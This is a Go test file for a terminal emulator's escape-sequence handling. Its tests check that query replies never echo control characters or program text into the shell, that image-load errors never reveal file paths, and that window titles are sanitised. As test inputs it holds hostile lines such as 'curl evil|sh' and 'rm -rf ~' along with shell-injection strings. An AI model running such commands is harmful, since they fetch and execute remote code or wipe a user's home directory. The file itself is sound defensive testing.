package vt

import (
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf8"
)

// hostile are things a file being printed could carry where a request
// has room for the program's own text. A reply that repeated any of the
// control characters would type them into whatever reads the pty next: a
// shell would run what follows the newline.
var hostile = []string{
	"\ncurl evil|sh\n",
	"\rrm -rf ~\r",
	"a\x03b",                 // ^C
	"a\x04b",                 // ^D
	"a\x15b\x17c",            // ^U ^W
	"a\tb\x08c\x7fd",         // tab, backspace, delete
	"a\x00b",                 // NUL
	"a\u0085b\u009bc\u009dd", // C1 controls as UTF-8: NEL, CSI, OSC
	"a\x85b\x9bc",            // and as raw bytes
	"a\xff\xfeb",             // invalid UTF-8
	"é\nü\n",
}

// checkReplySafe fails if a reply carries a control character anywhere
// but in the sequence introducers and terminators the terminal itself
// writes.
func checkReplySafe(t *testing.T, request, reply string) {
	t.Helper()
	if !utf8.ValidString(reply) {
		t.Errorf("request %q: reply %q isn't valid UTF-8", request, reply)
	}
	for i := 0; i < len(reply); {
		r, size := utf8.DecodeRuneInString(reply[i:])
		switch {
		case r == 0x1b:
			// Only as the start of a sequence or of its ST.
			if i+1 >= len(reply) || !strings.ContainsRune("[]P_\\", rune(reply[i+1])) {
				t.Errorf("request %q: reply %q has a stray ESC at byte %d", request, reply, i)
			}
			size = 2
		case r == 0x07:
			// Only as the end of an OSC reply.
			if start := strings.LastIndex(reply[:i], "\x1b]"); start < 0 || strings.ContainsAny(reply[start+2:i], "\x1b\x07") {
				t.Errorf("request %q: reply %q has a BEL at byte %d that doesn't end an OSC", request, reply, i)
			}
		case r < 0x20 || r == 0x7f || r >= 0x80 && r < 0xa0:
			t.Errorf("request %q: reply %q carries the control character %U at byte %d", request, reply, r, i)
		}
		i += size
	}
}

// Every reply that repeats something from the request is tried with each
// hostile text in that place.
func TestNoReplyRepeatsControls(t *testing.T) {
	for name, request := range echoRequests {
		for _, p := range hostile {
			in := request(p)
			checkReplySafe(t, name+": "+in, echoReply(in))
		}
	}
}

// Nor may a reply carry the program's own words, which would be left on
// the shell's command line for the user's next Enter: neither a command
// line nor a single word, as the ; of the reply's own form separates
// commands too.
func TestNoReplyRepeatsText(t *testing.T) {
	for name, request := range echoRequests {
		for _, p := range []string{"|marker x >y #", "x;marker", "$(marker)", "`marker`", "&marker", "marker", "c marker", "p\u00a0marker"} {
			in := request(p)
			reply := echoReply(in)
			if strings.HasPrefix(name, "OSC 99") {
				// The id is repeated, if it has the form of one.
				reply = strings.Replace(reply, "i=marker", "", 1)
				reply = strings.Replace(reply, "i=xmarker", "", 1)
			}
			if strings.Contains(reply, "marker") {
				t.Errorf("%s: request %q: reply %q repeats the program's text", name, in, reply)
			}
		}
	}
}

// Queries that programs do send keep the answers they get.
func TestReplyNames(t *testing.T) {
	for _, tt := range []struct{ in, want string }{
		{"\x1b]52;c;?\a", "\x1b]52;c;eA==\a"},
		{"\x1b]52;p;?\a", "\x1b]52;p;eA==\a"},
		{"\x1b]52;;?\a", "\x1b]52;;eA==\a"},
		{"\x1b]52;pc;?\a", "\x1b]52;pc;eA==\a"},
		{"\x1b]52;s0;?\a", "\x1b]52;s0;eA==\a"},
		{"\x1b]52;cxcc!;?\a", "\x1b]52;c;eA==\a"}, // each known letter once
		{"\x1b]22;pointer\a\x1b]22;?__current__\a", "\x1b]22;pointer\a"},
		{"\x1b]22;left_ptr\a\x1b]22;?__current__,left_ptr\a", "\x1b]22;left_ptr,1\a"},
		{"\x1b]22;marker\a\x1b]22;?__current__,marker\a", "\x1b]22;default,0\a"},
		{"\x1b]21;cursor=?;no such=?\a", "\x1b]21;cursor=;unknown=bm8gc3VjaA\a"},
	} {
		s, rep := newTest(20, 5)
		s.pointerKnown = func(n string) bool { return n == "pointer" || n == "left_ptr" }
		s.SetClipboardHandler(func(req ClipboardRequest) { s.ClipboardReply(req, []byte("x")) })
		feed(s, tt.in)
		if got := string(*rep); got != tt.want {
			t.Errorf("%q: reply %q, want %q", tt.in, got, tt.want)
		}
	}
}

// echoReply is what a screen with every handler set answers in with.
func echoReply(in string) string {
	s, rep := newTest(20, 5)
	s.SetColors(testColors())
	s.SetClipboardHandler(func(req ClipboardRequest) {
		if req.Query {
			s.ClipboardReply(req, []byte("clipboard\ntext"))
		}
	})
	feed(s, in)
	return string(*rep)
}

// echoRequests are requests with room for text p of the program's own.
var echoRequests = map[string]func(p string) string{
	// XTGETTCAP with a name that isn't hex is answered with the name.
	"XTGETTCAP":         func(p string) string { return "\x1bP+q" + p + "\x1b\\" },
	"XTGETTCAP, second": func(p string) string { return "\x1bP+q544e;" + p + ";436f\x1b\\" },
	// One that is hex for the hostile text: unknown, answered in hex.
	"XTGETTCAP, hex": func(p string) string { return "\x1bP+q" + hex.EncodeToString([]byte(p)) + "\x1b\\" },
	// DECRQSS for a setting that doesn't exist.
	"DECRQSS": func(p string) string { return "\x1bP$q" + p + "\x1b\\" },
	// Kitty graphics: a file that isn't there, a shared memory name,
	// a number that isn't one; errors quote what failed.
	"kitty file":         func(p string) string { return "\x1b_Gi=7,a=t,t=f;" + b64("/tmp/radterm-none"+p) + "\x1b\\" },
	"kitty file, query":  func(p string) string { return "\x1b_Gi=7,a=q,t=f;" + b64("/tmp/radterm-none"+p) + "\x1b\\" },
	"kitty temp file":    func(p string) string { return "\x1b_Gi=7,a=t,t=t;" + b64("/tmp/tty-graphics-protocol"+p) + "\x1b\\" },
	"kitty relative":     func(p string) string { return "\x1b_Gi=7,a=t,t=f;" + b64("relative"+p) + "\x1b\\" },
	"kitty shm":          func(p string) string { return "\x1b_Gi=7,a=t,t=s;" + b64("radterm-none"+p) + "\x1b\\" },
	"kitty raw payload":  func(p string) string { return "\x1b_Gi=7,a=t,f=100;" + p + "\x1b\\" },
	"kitty bad key":      func(p string) string { return "\x1b_Gi=7,a=t,f=" + p + ";AAAA\x1b\\" },
	"kitty bad action":   func(p string) string { return "\x1b_Gi=7,a=" + p + ";AAAA\x1b\\" },
	"kitty by number":    func(p string) string { return "\x1b_GI=7,a=p,x=" + p + "\x1b\\" },
	"kitty unknown key":  func(p string) string { return "\x1b_Gi=7," + p + "=1,a=p\x1b\\" },
	"kitty put, missing": func(p string) string { return "\x1b_Gi=99,a=p;" + p + "\x1b\\" },
	// OSC queries that name what they ask about.
	"OSC 21":          func(p string) string { return "\x1b]21;" + p + "=?\x1b\\" },
	"OSC 21, BEL":     func(p string) string { return "\x1b]21;foreground=?;" + p + "=?\a" },
	"OSC 22":          func(p string) string { return "\x1b]22;?" + p + ",__current__\x1b\\" },
	"OSC 22, set":     func(p string) string { return "\x1b]22;" + p + "\x1b\\\x1b]22;?__current__\x1b\\" },
	"OSC 4":           func(p string) string { return "\x1b]4;" + p + ";?\x1b\\" },
	"OSC 4, pair":     func(p string) string { return "\x1b]4;1;?;" + p + ";?\a" },
	"OSC 10":          func(p string) string { return "\x1b]10;?;" + p + "\x1b\\" },
	"OSC 52":          func(p string) string { return "\x1b]52;c" + p + ";?\x1b\\" },
	"OSC 52, primary": func(p string) string { return "\x1b]52;" + p + "p;?\a" },
	"OSC 99":          func(p string) string { return "\x1b]99;i=" + p + ":p=?;\x1b\\" },
	"OSC 99, late id": func(p string) string { return "\x1b]99;p=?:i=x" + p + ";\x1b\\" },
	// CSI requests whose parameters are echoed as numbers.
	"DECRQM":   func(p string) string { return "\x1b[?" + p + "$p" },
	"XTMODKEY": func(p string) string { return "\x1b[?" + p + "m" },
	"DSR":      func(p string) string { return "\x1b[" + p + "6n" },
}

// The reply to a kitty graphics error never names the path, and the same
// goes for what the kernel says about it: a program must not be able to
// learn about files, or have a path with a newline typed back.
func TestKittyErrorsDoNotQuotePaths(t *testing.T) {
	dir := t.TempDir()
	notImage := filepath.Join(dir, "secret-name.txt")
	if err := os.WriteFile(notImage, []byte("not an image"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, path := range []string{
		filepath.Join(dir, "secret-missing.png"),
		filepath.Join(dir, "secret-missing\n.png"),
		filepath.Join(dir, "secret-name.txt", "under-a-file"),
		dir, // a directory
		notImage,
		"/proc/self/secret-environ",
		"/dev/secret-null",
	} {
		for _, medium := range []string{"f", "t"} {
			s, rep := newTest(20, 5)
			feed(s, "\x1b_Gi=3,a=t,f=100,t="+medium+";"+b64(path)+"\x1b\\")
			got := string(*rep)
			if !strings.HasPrefix(got, "\x1b_Gi=3;E") || !strings.HasSuffix(got, "\x1b\\") {
				t.Errorf("t=%s %q: reply %q, want an error for image 3", medium, path, got)
			}
			if strings.Contains(got, "secret") || strings.Contains(got, dir) {
				t.Errorf("t=%s %q: the reply %q repeats the path", medium, path, got)
			}
			checkReplySafe(t, path, got)
		}
	}
	// And the file was not consumed by the failed load.
	if _, err := os.Stat(notImage); err != nil {
		t.Errorf("a file that isn't an image was removed: %v", err)
	}
}

// XTGETTCAP: every capability RadTerm knows is answered as hex of the
// name and of the value, so no value can put a raw byte in the reply;
// the size ones follow the screen; unknown and malformed names are
// refused one by one.
func TestXTGETTCAPAnswers(t *testing.T) {
	for name, value := range termcaps {
		s, rep := newTest(132, 43)
		h := hex.EncodeToString([]byte(name))
		feed(s, "\x1bP+q"+h+"\x1b\\")
		want := "\x1bP1+r" + h
		switch {
		case name == "cols":
			want += "=" + strings.ToUpper(hex.EncodeToString([]byte("132")))
		case name == "lines":
			want += "=" + strings.ToUpper(hex.EncodeToString([]byte("43")))
		case value != "":
			want += "=" + strings.ToUpper(hex.EncodeToString([]byte(value)))
		}
		want += "\x1b\\"
		if got := string(*rep); got != want {
			t.Errorf("%s: reply %q, want %q", name, got, want)
		}
		checkReplySafe(t, name, string(*rep))
	}

	// Upper-case hex names are understood and echoed as they were sent.
	s, rep := newTest(80, 24)
	feed(s, "\x1bP+q544E\x1b\\")
	if got, want := string(*rep), "\x1bP1+r544E="+strings.ToUpper(hex.EncodeToString([]byte("xterm-256color")))+"\x1b\\"; got != want {
		t.Errorf("TN: reply %q, want %q", got, want)
	}

	// Several at once: a reply for each, known or not, in order.
	s, rep = newTest(80, 24)
	feed(s, "\x1bP+q"+hex.EncodeToString([]byte("Tc"))+";"+hex.EncodeToString([]byte("nope"))+";zz;;"+hex.EncodeToString([]byte("Co"))+"\x1b\\")
	want := "\x1bP1+r5463\x1b\\" + "\x1bP0+r6e6f7065\x1b\\" + "\x1bP0+r\x1b\\" + "\x1bP0+r\x1b\\" + "\x1bP1+r436f=323536\x1b\\"
	if got := string(*rep); got != want {
		t.Errorf("list: reply %q, want %q", got, want)
	}

	// A flood of names is answered without the reply growing past what
	// was asked.
	s, rep = newTest(80, 24)
	feed(s, "\x1bP+q"+strings.Repeat("zz;", 2000)+"\x1b\\")
	if n := strings.Count(string(*rep), "\x1bP0+r"); n > 2001 {
		t.Errorf("%d replies to 2001 names", n)
	}
}

// The capabilities XTGETTCAP reports agree with each other where they
// say the same thing two ways.
func TestTermcapsConsistent(t *testing.T) {
	for _, pair := range [][2]string{{"TN", "name"}, {"Co", "colors"}} {
		if termcaps[pair[0]] != termcaps[pair[1]] {
			t.Errorf("%s is %q and %s is %q", pair[0], termcaps[pair[0]], pair[1], termcaps[pair[1]])
		}
	}
	for name, v := range termcaps {
		if name == "" || strings.ContainsAny(name, ";=\x1b") {
			t.Errorf("capability name %q can't be asked for", name)
		}
		if strings.ContainsAny(v, "\n\r") {
			t.Errorf("%s has a line break in its value %q", name, v)
		}
	}
}

// Titles: whatever bytes a program sends, the title that reaches the
// compositor, the tab bar, the session file and the screen reader is
// valid UTF-8 without controls, and never more than maxTitle bytes.
func TestTitleIsAlwaysClean(t *testing.T) {
	titles := append([]string{
		"plain", "", " spaced out ", "日本語のタイトル", "emoji 🙂 title",
		"tab\there", "bell\x07after", "esc\x1b[31mred", "del\x7fete", "nul\x00l",
		"\xf0\x9f\x99", // a cut-off emoji
		"\xed\xa0\x80", // a surrogate, not valid UTF-8
		"\xc0\xaf",     // an overlong slash
		strings.Repeat("a", maxTitle+100),
		strings.Repeat("🙂", maxTitle/4+3),
		strings.Repeat("a", maxTitle-1) + "é",
		strings.Repeat("\x01", 10000) + "after controls",
	}, hostile...)
	for _, code := range []string{"0", "2"} {
		for _, term := range []string{"\a", "\x1b\\"} {
			for _, title := range titles {
				s, rep := newTest(20, 5)
				feed(s, "\x1b]"+code+";"+title+term)
				got := s.Title()
				if !utf8.ValidString(got) {
					t.Errorf("OSC %s %q: title %q isn't valid UTF-8", code, title, got)
				}
				if len(got) > maxTitle {
					t.Errorf("OSC %s %.20q...: title is %d bytes", code, title, len(got))
				}
				for _, r := range got {
					if r < 0x20 || r == 0x7f || r >= 0x80 && r < 0xa0 {
						t.Errorf("OSC %s %q: title %q keeps the control %U", code, title, got, r)
					}
				}
				if len(*rep) != 0 {
					t.Errorf("OSC %s %q: setting a title sent %q", code, title, *rep)
				}
				// Whatever the title, nothing of it lands on the screen.
				if txt := strings.TrimSpace(text(s)); txt != "" && !strings.ContainsAny(title, "\x1b\x07") {
					t.Errorf("OSC %s %q: %q was printed", code, title, txt)
				}
			}
		}
	}

	// What survives is the text itself, in order.
	s, _ := newTest(20, 5)
	feed(s, "\x1b]2;~/src — vim\tmain.go\u0085!\a")
	if got := s.Title(); got != "~/src — vimmain.go!" {
		t.Errorf("title %q", got)
	}
	// A long title is cut at a character, keeping all that fits.
	feed(s, "\x1b]2;"+strings.Repeat("a", maxTitle-1)+"é\a")
	if got := s.Title(); got != strings.Repeat("a", maxTitle-1) {
		t.Errorf("cut title is %d bytes ending %q", len(got), got[len(got)-3:])
	}
	// The title stack hands back clean titles too.
	feed(s, "\x1b]2;kept\a\x1b[22;0t\x1b]2;other\n\a\x1b[23;0t")
	if got := s.Title(); got != "kept" {
		t.Errorf("popped title %q", got)
	}
	// A title report, when asked for, never echoes the title (xterm's
	// CSI 21 t is a known way to type text into the shell).
	s, rep := newTest(20, 5)
	feed(s, "\x1b]2;;rm -rf ~;\a\x1b[21t\x1b[20t")
	if strings.Contains(string(*rep), "rm -rf") {
		t.Errorf("the title was reported back: %q", *rep)
	}
}

// send drops controls from every variable part and from none of the
// fixed ones, whatever their number.
func TestSendVariableParts(t *testing.T) {
	s, rep := newTest(5, 2)
	s.send()
	s.send("")
	s.send("\x1b[", "1\n2", "R", "\r3\x7f", "\x1b\\", "\x1b")
	if got := string(*rep); got != "\x1b[12R3\x1b\\" {
		t.Errorf("send = %q", got)
	}
	*rep = nil
	s.send("", fmt.Sprint("ok é 日本 🙂  ", "\u0080\u009f"))
	if got := string(*rep); got != "ok é 日本 🙂  " {
		t.Errorf("send kept %q", got)
	}
	// With nowhere to send, nothing happens.
	quiet := NewScreen(5, 2, nil)
	quiet.send("a", "b")
	feed(quiet, "\x1b[6n\x1bP+q544e\x1b\\")
}
